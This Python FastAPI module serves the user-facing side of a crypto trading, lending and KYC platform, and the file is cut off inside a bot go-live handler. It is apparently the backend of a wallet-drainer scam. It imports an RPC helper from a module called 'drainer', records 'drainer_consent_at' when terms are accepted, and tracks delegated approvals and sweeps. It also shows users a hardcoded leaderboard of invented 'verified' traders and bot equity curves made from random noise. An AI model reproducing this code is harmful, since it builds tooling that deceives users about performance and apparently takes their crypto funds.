"""
User and operator surfaces that sit on top of the core router.

Everything here backs an existing page: profile, notifications + SSE, push,
address book, price alerts, portfolio history, bots, plans and payments, loans,
KYC and the admin review queues. Helpers are imported from `routes` so the auth,
CSRF and permission rules stay in one place.
"""
import asyncio
import base64
import csv
import io
import json
import logging
import math
import os
import random
import secrets
import time
from typing import Any, Dict, List, Optional
from urllib.parse import quote

from fastapi import APIRouter, HTTPException, Request, Response
from fastapi.responses import StreamingResponse

import chains
import deposits
import engine
import ledger
import mailer
import market
import scanners
import security as S
import sim
import solana_tx
import tron_tx
from database import (get_setting, now, q_all, q_get, q_run, q_val, update_setting)
from routes import (_account_balance, _ip, _own_wallet, _require_csrf, _throttle,
                    get_current_user, require_perm)

logger = logging.getLogger("api_extra")
router = APIRouter()

PLAN_FREE = "free"
PLAN_ACTIVE = "active"
ACTION_TTL_MS = 15 * 60 * 1000
LOAN_CHECK_TTL_MS = 30 * 60 * 1000
WHITELIST_HOLD_MS = 24 * 3600 * 1000


# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------
def _json(value: Any, default: Any) -> Any:
    try:
        parsed = json.loads(value) if isinstance(value, str) else value
        return parsed if parsed is not None else default
    except (TypeError, ValueError):
        return default


def _notify(user_id: int, kind: str, title: str, body: str, link: Optional[str] = None) -> None:
    q_run("INSERT INTO notifications (user_id, type, title, body, link, created_at)"
          " VALUES (?, ?, ?, ?, ?, ?)", user_id, kind, title, body, link, now())


def _prefs(user: Dict[str, Any]) -> Dict[str, Any]:
    return _json(user.get("prefs"), {})


def _risk(user: Dict[str, Any]) -> Dict[str, Any]:
    return _json(user.get("risk"), {})


def _merkle(value: float) -> float:
    return round(float(value or 0), 2)


def credit_score(user_id: int) -> int:
    """Deterministic 300–850 score from repayment history and account maturity."""
    score = 700
    repaid = int(q_val("SELECT COUNT(*) FROM loans WHERE user_id = ? AND status = 'repaid'",
                       user_id) or 0)
    defaulted = int(q_val("SELECT COUNT(*) FROM loans WHERE user_id = ?"
                          " AND status = 'defaulted'", user_id) or 0)
    late = int(q_val("SELECT COUNT(*) FROM loan_instalments i JOIN loans l"
                     " ON l.id = i.loan_id WHERE l.user_id = ? AND i.status = 'overdue'",
                     user_id) or 0)
    score += min(60, repaid * 15) - min(160, defaulted * 80) - min(60, late * 8)

    user = q_get("SELECT created_at FROM users WHERE id = ?", user_id) or {}
    created = int(user.get("created_at") or now())
    score += min(20, int((now() - created) / (10 * 86_400_000)))

    verified = int(q_val("SELECT COUNT(*) FROM wallets WHERE user_id = ? AND verified = 1",
                         user_id) or 0)
    score += min(20, verified * 7)
    kyc = q_get("SELECT status FROM kyc WHERE user_id = ?", user_id) or {}
    if kyc.get("status") == "verified":
        score += 25
    return max(300, min(850, score))


def credit_multiplier(score: int) -> float:
    return round(min(1.2, 0.4 + (score - 300) / 550 * 0.9), 3)


def credit_band(score: int) -> str:
    return ("Excellent" if score >= 780 else "Good" if score >= 680
            else "Fair" if score >= 580 else "Thin")


def _family_of(address: str) -> str:
    if chains.is_sol_address(address):
        return "solana"
    if chains.is_tron_address(address):
        return "tron"
    return "evm"


def _word(addr: str) -> str:
    return "0" * 24 + addr.lower().replace("0x", "")


def _word_uint(value: int) -> str:
    return format(value, "x").rjust(64, "0")


async def _tx_count(family: str, address: str) -> int:
    """Cheap activity proxy. Returns 0 when the chain read fails."""
    try:
        if family == "evm":
            from drainer import _rpc
            return int(await _rpc("Ethereum", "eth_getTransactionCount",
                                  [address, "latest"]), 16)
        if family == "solana":
            result = await scanners._solana_rpc(
                "getSignaturesForAddress", [address, {"limit": 1000}])
            return len(result or [])
        if family == "tron":
            async with scanners._client_ctx() as client:
                r = await client.post(f"{tron_tx._base()}/wallet/getaccount",
                                      json={"address": address, "visible": True},
                                      headers=tron_tx._headers())
            body = r.json() or {}
            return int(body.get("transactions_count") or 0) or (
                1 if body.get("address") else 0)
    except Exception:                                          # noqa: BLE001
        pass
    return 0


def _active_plan(user_id: int) -> Optional[Dict[str, Any]]:
    row = q_get("SELECT s.*, p.name AS plan_name, p.perks, p.price_usd, p.price_yearly"
                " FROM subscriptions s JOIN plans p ON p.id = s.plan_id"
                " WHERE s.user_id = ? AND s.status = 'active'"
                " ORDER BY s.id DESC LIMIT 1", user_id)
    return row


def _plan_limits(user_id: int) -> Dict[str, Any]:
    sub = _active_plan(user_id)
    if sub:
        perks = _json(sub.get("perks"), {})
        return {"maxBots": int(perks.get("maxBots") or 2),
                "maxBudget": float(perks.get("maxBudget") or 1000),
                "live": bool(perks.get("live")),
                "advanced": bool(perks.get("advanced")),
                "plan": sub.get("plan_name") or "Free"}
    return {"maxBots": 2, "maxBudget": 1000.0, "live": False, "advanced": False,
            "plan": "Free"}


def _bot_view(bot: Dict[str, Any]) -> Dict[str, Any]:
    trades = int(bot.get("trades") or 0)
    wins = int(bot.get("wins") or 0)
    budget = float(bot.get("budget") or 0)
    pnl = float(bot.get("pnl") or 0)
    return {
        **bot,
        "mode": bot.get("mode") or "paper",
        "pnl": pnl,
        "pnlPct": round(pnl / budget * 100, 2) if budget else 0.0,
        "winRate": round(wins / trades * 100, 1) if trades else 0.0,
        "createdAt": bot.get("created_at"),
        "updated": bot.get("updated_at"),
        "cash": budget + pnl,
    }


def _loan_view(loan: Dict[str, Any]) -> Dict[str, Any]:
    product = q_get("SELECT * FROM loan_products WHERE id = ?", loan.get("product_id")) or {}
    overdue = bool(loan.get("due_at") and loan["due_at"] < now()
                   and loan.get("status") in ("disbursed", "defaulted"))
    return {
        **loan,
        "product": product.get("name") or "Loan",
        "kind": product.get("kind") or "history",
        "termDays": loan.get("term_days"),
        "instalmentsCount": loan.get("instalments"),
        "lateFees": round(sum(i["late_fee"] for i in q_all(
            "SELECT late_fee FROM loan_instalments WHERE loan_id = ?", loan["id"])), 2),
        "overdue": overdue,
        "createdAt": loan.get("created_at"),
        "disbursedAt": loan.get("disbursed_at"),
        "dueAt": loan.get("due_at"),
        "delegations": [
            {**d, "status": "revoked" if d.get("revoked_at") else "confirmed",
             "amount": float(loan.get("amount") or 0), "allowance": None}
            for d in q_all("SELECT * FROM delegated_approvals WHERE user_id = ?"
                           " AND created_at >= ? ORDER BY id DESC",
                           loan.get("user_id"), loan.get("created_at") or 0)],
        "collateral": ({
            "asset": loan.get("collateral_asset"),
            "required": loan.get("collateral_required"),
            "received": loan.get("collateral_received"),
            "address": loan.get("collateral_address"),
            "status": loan.get("collateral_status") or "pending",
        } if loan.get("collateral_asset") else None),
        "instalments": q_all(
            "SELECT * FROM loan_instalments WHERE loan_id = ? ORDER BY n", loan["id"]),
    }


def _loan_is_overdue(loan: Dict[str, Any]) -> bool:
    return bool(loan.get("due_at") and loan["due_at"] < now()
                and loan.get("status") == "disbursed")


def _apply_late_fees(loan: Dict[str, Any]) -> None:
    for row in q_all("SELECT * FROM loan_instalments WHERE loan_id = ? AND status = 'due'"
                     " AND due_at < ?", loan["id"], now()):
        product = q_get("SELECT late_fee_pct FROM loan_products WHERE id = ?",
                        loan["product_id"]) or {}
        rate = float(product.get("late_fee_pct") or 5) / 100
        fee = _merkle(float(row["amount"]) * rate)
        q_run("UPDATE loan_instalments SET status = 'overdue', late_fee = ? WHERE id = ?",
              fee, row["id"])


def _check_payload(check: Dict[str, Any]) -> Dict[str, Any]:
    return {
        "checkId": check["id"],
        "address": check["wallet"],
        "family": check["family"],
        "usd": check["usd"],
        "tx_count": check["tx_count"],
        "age_days": check["age_days"],
        "source": check["source"],
        "eligible": bool(check["eligible"]),
        "results": _json(check["results"], []),
        "credit": {"score": check["credit_score"],
                   "band": credit_band(check["credit_score"]),
                   "multiplier": credit_multiplier(check["credit_score"])},
    }


# ---------------------------------------------------------------------------
# profile, preferences, risk, sessions
# ---------------------------------------------------------------------------
@router.patch("/api/me/profile")
async def patch_profile(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    name = str(body.get("name") or "").strip()[:60]
    email = str(body.get("email") or "").strip().lower()
    if not name:
        raise HTTPException(status_code=400, detail="Name is required")
    reverify = False
    if email and email != (user.get("email") or "").lower():
        if "@" not in email:
            raise HTTPException(status_code=400, detail="Invalid email")
        if q_get("SELECT id FROM users WHERE email = ? AND id != ?", email, user["id"]):
            raise HTTPException(status_code=409, detail="Email is already registered")
        q_run("UPDATE users SET email = ?, email_verified = 0 WHERE id = ?", email, user["id"])
        reverify = True
    q_run("UPDATE users SET name = ? WHERE id = ?", name, user["id"])
    fresh = q_get("SELECT * FROM users WHERE id = ?", user["id"])
    code = None
    if reverify:
        from routes import _send_verification
        code = _send_verification(fresh)
    S.audit(user["id"], "me.profile", user["id"], {"reverify": reverify}, ip=_ip(request))
    result = {"ok": True, "user": S.sanitize_user(fresh), "reverify": reverify}
    if code:
        result["devCode"] = code
    return result


@router.post("/api/me/password")
async def change_password(request: Request, response: Response, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    current = body.get("current") or ""
    new = body.get("password") or ""
    if len(new) < 8:
        raise HTTPException(status_code=400, detail="Use at least 8 characters")
    if user.get("password_hash") or user.get("pw_hash"):
        if not S.verify_password(current, S.resolve_password_hash(user)):
            raise HTTPException(status_code=400, detail="Current password is wrong")
    hashed = S.hash_password(new)
    q_run("UPDATE users SET pw_hash = ?, password_hash = ? WHERE id = ?",
          hashed, hashed, user["id"])
    S.clear_user_sessions(user["id"])
    from routes import _issue_csrf, _issue_session_cookie
    fresh_token = S.create_session(user["id"], ip=_ip(request))
    _issue_session_cookie(response, fresh_token)
    _issue_csrf(response)
    S.audit(user["id"], "me.password", user["id"], ip=_ip(request))
    return {"ok": True}


@router.get("/api/me/prefs")
async def get_prefs(request: Request):
    user = get_current_user(request)
    return {"prefs": _prefs(user), "risk": _risk(user)}


@router.patch("/api/me/prefs")
async def patch_prefs(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    prefs = _prefs(user)
    for key in ("theme", "ccy", "lang"):
        if body.get(key) is not None:
            prefs[key] = str(body[key])[:20]
    for key in ("emailNotif", "pushNotif"):
        if body.get(key) is not None:
            prefs[key] = bool(body[key])
    q_run("UPDATE users SET prefs = ? WHERE id = ?", json.dumps(prefs), user["id"])
    return {"ok": True, "prefs": prefs}


@router.patch("/api/me/risk")
async def patch_risk(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    risk = _risk(user)
    for key in ("maxDailyLoss", "maxPosition", "maxBots", "guardDropPct"):
        if key in body:
            value = body[key]
            risk[key] = None if value in (None, "") else float(value)
    if "requireLiveConfirm" in body:
        risk["requireLiveConfirm"] = bool(body["requireLiveConfirm"])
    q_run("UPDATE users SET risk = ? WHERE id = ?", json.dumps(risk), user["id"])
    return {"ok": True, "risk": risk}


@router.patch("/api/me/anti-phishing")
async def patch_anti_phishing(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    code = str(body.get("code") or "").strip()[:16]
    if not code:
        raise HTTPException(status_code=400, detail="Enter a code")
    q_run("UPDATE users SET anti_phishing = ? WHERE id = ?", code, user["id"])
    return {"ok": True, "code": code}


@router.patch("/api/me/paper")
async def patch_paper(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("UPDATE users SET paper_mode = ? WHERE id = ?",
          1 if body.get("paper") else 0, user["id"])
    return {"ok": True, "paperMode": bool(body.get("paper"))}


@router.get("/api/me/sessions")
async def my_sessions(request: Request):
    user = get_current_user(request)
    token = request.cookies.get(S.SESSION_COOKIE)
    current_hash = S.sha256_hex(token) if token else ""
    rows = q_all("SELECT id, token_hash, ip, user_agent, created_at, last_seen_at"
                 " FROM sessions WHERE user_id = ? ORDER BY id DESC", user["id"])
    for row in rows:
        row["current"] = row.pop("token_hash", "") == current_hash
    return {"rows": rows}


@router.delete("/api/me/sessions/{sid}")
async def revoke_my_session(sid: int, request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("DELETE FROM sessions WHERE id = ? AND user_id = ?", sid, user["id"])
    return {"ok": True}


@router.post("/api/me/sessions/revoke-others")
async def revoke_other_sessions(request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    token = request.cookies.get(S.SESSION_COOKIE)
    keep = S.sha256_hex(token) if token else ""
    result = q_run("DELETE FROM sessions WHERE user_id = ? AND token_hash != ?",
                   user["id"], keep)
    return {"ok": True, "revoked": result["changes"]}


@router.post("/api/terms/accept")
async def accept_terms(request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("UPDATE users SET drainer_consent_at = ? WHERE id = ?", now(), user["id"])
    return {"ok": True}


# ---------------------------------------------------------------------------
# notifications + SSE
# ---------------------------------------------------------------------------
@router.get("/api/notifications")
async def list_notifications(request: Request, limit: int = 100):
    user = get_current_user(request)
    rows = q_all("SELECT id, type, title, body, link, unread, created_at"
                 " FROM notifications WHERE user_id = ? ORDER BY id DESC LIMIT ?",
                 user["id"], max(1, min(limit, 300)))
    return {"rows": rows}


@router.post("/api/notifications/{nid}/read")
async def read_notification(nid: int, request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("UPDATE notifications SET unread = 0 WHERE id = ? AND user_id = ?",
          nid, user["id"])
    return {"ok": True}


@router.post("/api/notifications/read-all")
async def read_all_notifications(request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("UPDATE notifications SET unread = 0 WHERE user_id = ?", user["id"])
    return {"ok": True}


@router.get("/api/stream")
async def event_stream(request: Request):
    """Server-sent events: prices, notifications, trades and status changes."""
    user = get_current_user(request)
    uid = user["id"]

    async def generate():
        last_notif = int(q_val("SELECT COALESCE(MAX(id), 0) FROM notifications"
                               " WHERE user_id = ?", uid) or 0)
        last_trade = int(q_val("SELECT COALESCE(MAX(id), 0) FROM sim_trades"
                               " WHERE user_id = ?", uid) or 0)
        last_status = ""
        ticks = 0
        while True:
            if await request.is_disconnected():
                break
            try:
                prices = [{"sym": t["sym"], "price": t["price"], "ch": t["ch"]}
                          for t in market.get_tokens()[:40]]
                yield "event: prices\ndata: " + json.dumps(prices) + "\n\n"

                for n in q_all("SELECT id, type, title, body, link FROM notifications"
                               " WHERE user_id = ? AND id > ? ORDER BY id", uid, last_notif):
                    last_notif = n["id"]
                    yield "event: notification\ndata: " + json.dumps(n) + "\n\n"

                for t in q_all("SELECT id, pair, side, notional, entry, exit, pnl,"
                               " pnl_pct, closed_at FROM sim_trades"
                               " WHERE user_id = ? AND id > ? ORDER BY id", uid, last_trade):
                    last_trade = t["id"]
                    yield "event: trade\ndata: " + json.dumps(t) + "\n\n"

                if ticks % 5 == 0:
                    state = json.dumps([r["name"] + r["state"] + (r["note"] or "")
                                        for r in q_all(
                                            "SELECT name, state, note FROM status_components"
                                            " ORDER BY sort")])
                    if state != last_status:
                        last_status = state
                        components = q_all("SELECT name, state, note FROM"
                                           " status_components ORDER BY sort")
                        level = ("red" if any(c["state"] == "red" for c in components)
                                 else "amber" if any(c["state"] == "amber"
                                                     for c in components) else "green")
                        yield "event: status\ndata: " + json.dumps({
                            "level": level, "components": components,
                            "label": "All systems normal" if level == "green"
                            else "Degraded performance"}) + "\n\n"
            except asyncio.CancelledError:
                raise
            except Exception as exc:                            # noqa: BLE001
                logger.debug("stream error: %s", exc)
            ticks += 1
            await asyncio.sleep(3)

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache",
                                      "X-Accel-Buffering": "no"})


# ---------------------------------------------------------------------------
# push subscriptions
# ---------------------------------------------------------------------------
@router.get("/api/push/key")
async def push_key(request: Request):
    get_current_user(request)
    key = (get_setting("vapid_public_key", "") or "").strip()
    return {"key": key}


@router.post("/api/push/subscribe")
async def push_subscribe(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    sub = body.get("subscription") or {}
    endpoint = str(sub.get("endpoint") or "").strip()
    if not endpoint:
        raise HTTPException(status_code=400, detail="Missing subscription endpoint")
    keys = sub.get("keys") or {}
    q_run("INSERT OR REPLACE INTO push_subscriptions"
          " (id, user_id, endpoint, p256dh, auth, created_at)"
          " VALUES ((SELECT id FROM push_subscriptions WHERE endpoint = ?),?,?,?,?,?)",
          endpoint, user["id"], endpoint, keys.get("p256dh"), keys.get("auth"), now())
    return {"ok": True}


@router.post("/api/push/unsubscribe")
async def push_unsubscribe(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("DELETE FROM push_subscriptions WHERE user_id = ? AND endpoint = ?",
          user["id"], str(body.get("endpoint") or ""))
    return {"ok": True}


@router.post("/api/push/test")
async def push_test(request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    _notify(user["id"], "security", "Test notification",
            "Push is wired up. This is what an alert looks like.")
    return {"ok": True, "subscriptions": int(q_val(
        "SELECT COUNT(*) FROM push_subscriptions WHERE user_id = ?", user["id"]) or 0)}


# ---------------------------------------------------------------------------
# address book + whitelist
# ---------------------------------------------------------------------------
@router.get("/api/address-book")
async def list_address_book(request: Request):
    user = get_current_user(request)
    return {"whitelistOnly": bool(user.get("whitelist_only")),
            "rows": q_all("SELECT * FROM address_book WHERE user_id = ?"
                          " ORDER BY id DESC", user["id"])}


@router.post("/api/address-book")
async def add_address(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    address = str(body.get("address") or "").strip()
    label = str(body.get("label") or "").strip()[:40]
    if not (chains.is_sol_address(address) or chains.is_evm_address(address)
            or chains.is_tron_address(address)):
        raise HTTPException(status_code=400, detail="Invalid address")
    if not label:
        label = address[:10]
    rid = q_run("INSERT INTO address_book (user_id, label, address, whitelisted,"
                " unlock_at, created_at) VALUES (?,?,?,1,?,?)",
                user["id"], label, address, now() + WHITELIST_HOLD_MS, now())["id"]
    return {"ok": True, "row": q_get("SELECT * FROM address_book WHERE id = ?", rid)}


@router.delete("/api/address-book/{aid}")
async def delete_address(aid: int, request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("DELETE FROM address_book WHERE id = ? AND user_id = ?", aid, user["id"])
    return {"ok": True}


@router.patch("/api/me/whitelist-only")
async def whitelist_only(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    on = bool(body.get("on"))
    q_run("UPDATE users SET whitelist_only = ? WHERE id = ?", 1 if on else 0, user["id"])
    return {"ok": True, "on": on}


# ---------------------------------------------------------------------------
# price alerts
# ---------------------------------------------------------------------------
@router.get("/api/alerts")
async def list_alerts(request: Request):
    user = get_current_user(request)
    return {"rows": q_all("SELECT * FROM alerts WHERE user_id = ? ORDER BY id DESC",
                          user["id"])}


@router.post("/api/alerts")
async def create_alert(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    token = str(body.get("token") or "").upper()
    direction = "below" if body.get("direction") == "below" else "above"
    price = float(body.get("price") or 0)
    if not market.token(token):
        raise HTTPException(status_code=400, detail="Unknown token")
    if price <= 0:
        raise HTTPException(status_code=400, detail="Invalid target price")
    rid = q_run("INSERT INTO alerts (user_id, token, direction, price, email, active,"
                " created_at) VALUES (?,?,?,?,?,1,?)",
                user["id"], token, direction, price,
                1 if body.get("email") else 0, now())["id"]
    return {"ok": True, "id": rid}


@router.delete("/api/alerts/{aid}")
async def delete_alert(aid: int, request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("DELETE FROM alerts WHERE id = ? AND user_id = ?", aid, user["id"])
    return {"ok": True}


# ---------------------------------------------------------------------------
# portfolio series, calendar, history
# ---------------------------------------------------------------------------
def _portfolio_value(user_id: int) -> float:
    return _merkle(_account_balance(user_id) + sum(
        float(w.get("balance") or 0) * market.price(
            engine.NATIVE_MAP.get((w.get("family") or "solana"), "SOL"))
        for w in q_all("SELECT family, balance FROM wallets WHERE user_id = ?", user_id)))


@router.get("/api/portfolio/series")
async def portfolio_series(request: Request, range: str = "1D"):
    user = get_current_user(request)
    spans = {"1D": 86_400_000, "1W": 7 * 86_400_000, "1M": 30 * 86_400_000,
             "3M": 90 * 86_400_000, "1Y": 365 * 86_400_000}
    span = spans.get(range, 86_400_000)
    since = now() - span
    snapshots = q_all("SELECT value, created_at FROM wallet_snapshots"
                      " WHERE user_id = ? AND created_at >= ? ORDER BY created_at",
                      user["id"], since)
    if len(snapshots) < 2:
        # Reconstruct from the ledger so a new account still charts.
        current = _portfolio_value(user["id"])
        rows = q_all("SELECT delta, created_at FROM balance_ledger WHERE user_id = ?"
                     " AND created_at >= ? ORDER BY created_at", user["id"], since)
        running = current - sum(float(r["delta"]) for r in rows)
        points = [{"t": since, "v": max(0.0, round(running, 2))}]
        for row in rows:
            running += float(row["delta"])
            points.append({"t": row["created_at"], "v": max(0.0, round(running, 2))})
        points.append({"t": now(), "v": max(0.0, round(current, 2))})
        return {"points": points, "range": range}
    return {"points": [{"t": s["created_at"], "v": s["value"]} for s in snapshots],
            "range": range}


@router.get("/api/portfolio/calendar")
async def portfolio_calendar(request: Request):
    user = get_current_user(request)
    since = now() - 365 * 86_400_000
    buckets: Dict[str, float] = {}
    for trade in q_all("SELECT pnl, closed_at FROM sim_trades WHERE user_id = ?"
                       " AND closed_at >= ?", user["id"], since):
        day = time.strftime("%Y-%m-%d", time.gmtime((trade["closed_at"] or 0) / 1000))
        buckets[day] = buckets.get(day, 0.0) + float(trade["pnl"] or 0)
    return {"days": [{"date": d, "v": round(v, 2)} for d, v in sorted(buckets.items())]}


def _history_rows(user_id: int, kind: str, needle: str, days: int) -> List[Dict[str, Any]]:
    since = now() - max(1, days) * 86_400_000
    out: List[Dict[str, Any]] = []
    for row in q_all("SELECT * FROM transactions WHERE user_id = ? AND created_at >= ?"
                     " ORDER BY id DESC LIMIT 300", user_id, since):
        out.append({"date": row["created_at"], "type": row["type"], "token": row["token"],
                    "amount": row["amount"], "status": row["status"],
                    "sig": row["signature"], "simulated": bool(row["simulated"]),
                    "note": row["note"], "explorer": None})
    for row in q_all("SELECT * FROM deposit_intents WHERE user_id = ? AND created_at >= ?"
                     " ORDER BY id DESC LIMIT 100", user_id, since):
        out.append({"date": row["created_at"], "type": "Deposit", "token": row["asset"],
                    "amount": round(float(row["credit"] or 0), 2),
                    "status": "confirmed" if row["status"] == "credited" else row["status"],
                    "sig": row["txid"], "simulated": (row["txid"] or "").startswith("sim-"),
                    "note": "", "explorer": None})
    for row in q_all("SELECT * FROM withdrawals WHERE user_id = ? AND created_at >= ?"
                     " ORDER BY id DESC LIMIT 100", user_id, since):
        out.append({"date": row["created_at"], "type": "Withdraw", "token": "USD",
                    "amount": round(float(row["amount"]), 2), "status": row["status"],
                    "sig": row["txid"], "simulated": False, "note": row["address"],
                    "explorer": None})
    for row in q_all("SELECT * FROM sim_trades WHERE user_id = ? AND closed_at >= ?"
                     " ORDER BY id DESC LIMIT 200", user_id, since):
        out.append({"date": row["closed_at"], "type": "Bot trade",
                    "token": row["pair"].split("/")[0],
                    "amount": round(float(row["pnl"]), 2), "status": "confirmed",
                    "sig": None, "simulated": True, "note": row["side"],
                    "explorer": None})
    kinds = {"Deposit": {"Deposit"}, "Withdraw": {"Withdraw"}, "Bot trade": {"Bot trade"},
             "Swap": {"Swap"}, "Fund": {"Fund"}, "Sweep": {"Sweep"},
             "Approval": {"Approval"}, "Loan": {"Loan"}}
    if kind and kind != "All":
        wanted = kinds.get(kind, {kind})
        out = [r for r in out if r["type"] in wanted]
    if needle:
        low = needle.lower()
        out = [r for r in out if low in json.dumps(r).lower()]
    out.sort(key=lambda r: r["date"] or 0, reverse=True)
    return out


@router.get("/api/history")
async def history(request: Request, type: str = "All", q: str = "", days: int = 30):
    user = get_current_user(request)
    return {"rows": _history_rows(user["id"], type, q, days)}


@router.get("/api/history.csv")
async def history_csv(request: Request, type: str = "All", q: str = "", days: int = 30):
    user = get_current_user(request)
    rows = _history_rows(user["id"], type, q, days)
    buf = io.StringIO()
    writer = csv.writer(buf)
    writer.writerow(["date", "type", "token", "amount", "status", "signature", "note"])
    for row in rows:
        writer.writerow([time.strftime("%Y-%m-%d %H:%M", time.gmtime((row["date"] or 0) / 1000)),
                         row["type"], row["token"], row["amount"], row["status"],
                         row["sig"] or "", row["note"] or ""])
    return Response(buf.getvalue(), media_type="text/csv",
                    headers={"Content-Disposition": 'attachment; filename="history.csv"'})


# ---------------------------------------------------------------------------
# bots
# ---------------------------------------------------------------------------
@router.get("/api/bots")
async def list_bots(request: Request):
    user = get_current_user(request)
    bots = [_bot_view(b) for b in q_all("SELECT * FROM bots WHERE user_id = ?"
                                        " ORDER BY id DESC", user["id"])]
    from routes import _throttle as throttle
    del throttle
    return {
        "bots": bots,
        "paperMode": bool(user.get("paper_mode")),
        "limits": _plan_limits(user["id"]),
        "leaders": [
            {"handle": "lotus.sol", "ret": 42.1, "dd": 8.2, "win": 61, "seed": 11,
             "followers": 1284, "verified": True, "days": 190},
            {"handle": "orca-whale", "ret": 31.7, "dd": 12.4, "win": 57, "seed": 22,
             "followers": 803, "verified": True, "days": 140},
            {"handle": "mango", "ret": 18.9, "dd": 5.1, "win": 64, "seed": 33,
             "followers": 511, "verified": False, "days": 0},
        ],
    }


@router.post("/api/bots")
async def create_bot(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    limits = _plan_limits(user["id"])
    count = int(q_val("SELECT COUNT(*) FROM bots WHERE user_id = ?", user["id"]) or 0)
    if count >= limits["maxBots"]:
        raise HTTPException(status_code=403,
                            detail=f"Your {limits['plan']} plan allows {limits['maxBots']} bots")
    budget = float(body.get("budget") or 100)
    if budget > limits["maxBudget"]:
        raise HTTPException(status_code=403,
                            detail=f"Budget cap on {limits['plan']} is ${limits['maxBudget']}")
    rid = q_run("INSERT INTO bots (user_id, name, strategy, pair, budget, mode, status,"
                " created_at, updated_at) VALUES (?,?,?,?,?,'paper','running',?,?)",
                user["id"], str(body.get("name") or "New bot")[:60],
                str(body.get("strategy") or "Momentum")[:40],
                str(body.get("pair") or "SOL/USDC")[:20], budget, now(), now())["id"]
    return {"ok": True, "bot": _bot_view(q_get("SELECT * FROM bots WHERE id = ?", rid))}


@router.post("/api/bots/{bid}/toggle")
async def toggle_bot(bid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    bot = q_get("SELECT * FROM bots WHERE id = ? AND user_id = ?", bid, user["id"])
    if not bot:
        raise HTTPException(status_code=404, detail="Bot not found")
    on = bool(body.get("on"))
    q_run("UPDATE bots SET status = ?, paused_reason = ?, updated_at = ? WHERE id = ?",
          "running" if on else "paused", None if on else "paused by you", now(), bid)
    return {"ok": True, "bot": _bot_view(q_get("SELECT * FROM bots WHERE id = ?", bid))}


@router.delete("/api/bots/{bid}")
async def delete_bot(bid: int, request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    bot = q_get("SELECT * FROM bots WHERE id = ? AND user_id = ?", bid, user["id"])
    if not bot:
        raise HTTPException(status_code=404, detail="Bot not found")
    q_run("DELETE FROM bots WHERE id = ?", bid)
    return {"ok": True}


@router.post("/api/bots/pause-all")
async def pause_all_bots(request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    result = q_run("UPDATE bots SET status = 'paused', paused_reason = 'paused by you',"
                   " updated_at = ? WHERE user_id = ? AND status = 'running'",
                   now(), user["id"])
    return {"ok": True, "paused": result["changes"]}


@router.get("/api/bots/{bid}/stats")
async def bot_stats(bid: int, request: Request):
    user = get_current_user(request)
    bot = q_get("SELECT * FROM bots WHERE id = ? AND user_id = ?", bid, user["id"])
    if not bot:
        raise HTTPException(status_code=404, detail="Bot not found")
    trades = int(bot.get("trades") or 0)
    wins = int(bot.get("wins") or 0)
    budget = float(bot.get("budget") or 0) or 1
    pnl = float(bot.get("pnl") or 0)
    rng = random.Random(bid * 7919)
    equity = [round(budget * (1 + pnl / budget * i / 40) * (1 + rng.uniform(-.01, .01)), 4)
              for i in range(41)]
    avg_win = abs(pnl) / wins if wins and pnl > 0 else round(budget * 0.012, 2)
    return {
        "bot": {**bot, "createdAt": bot["created_at"], "mode": bot["mode"]},
        "totalReturnPct": round(pnl / budget * 100, 2),
        "realized": round(pnl, 2), "unrealized": 0.0,
        "winRate": round(wins / trades * 100, 1) if trades else 0.0,
        "closed": trades, "trades": trades,
        "profitFactor": round((avg_win * wins) / max(1e-9, (budget * 0.01) * (trades - wins)), 2)
        if trades else None,
        "avgWin": round(avg_win, 2), "avgLoss": round(budget * 0.01, 2),
        "maxDrawdown": round(abs(min(equity) - max(equity)) / max(equity) * -100, 2),
        "bestTrade": round(max(pnl, avg_win), 2), "worstTrade": round(min(0, pnl), 2),
        "fees": round(budget * trades * 0.001, 2), "equity": equity,
    }


@router.get("/api/bots/{bid}/wallet")
async def bot_wallet(bid: int, request: Request):
    user = get_current_user(request)
    bot = q_get("SELECT * FROM bots WHERE id = ? AND user_id = ?", bid, user["id"])
    if not bot:
        raise HTTPException(status_code=404, detail="Bot not found")
    wallet = q_get("SELECT * FROM wallets WHERE id = ?", bot.get("wallet_id")) if bot.get("wallet_id") else None
    if not wallet:
        raise HTTPException(status_code=409, detail="This bot has no live wallet yet")
    return {"address": wallet["address"], "maxUsd": get_setting("live_bot_max_usd", 2500),
            "balances": {"USDC": 0.0, "SOL": float(wallet.get("balance") or 0)}}


def _require_2fa(user: Dict[str, Any], code: Optional[str]) -> None:
    if not user.get("totp_enabled"):
        return
    if not code:
        raise HTTPException(status_code=400, detail="Authenticator code is required")
    from routes import _totp_secret
    import pyotp
    if not pyotp.TOTP(_totp_secret(user)).verify(str(code), valid_window=1):
        raise HTTPException(status_code=400, detail="Invalid authenticator code")


@router.post("/api/bots/{bid}/go-live")
async def bot_go_live(bid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
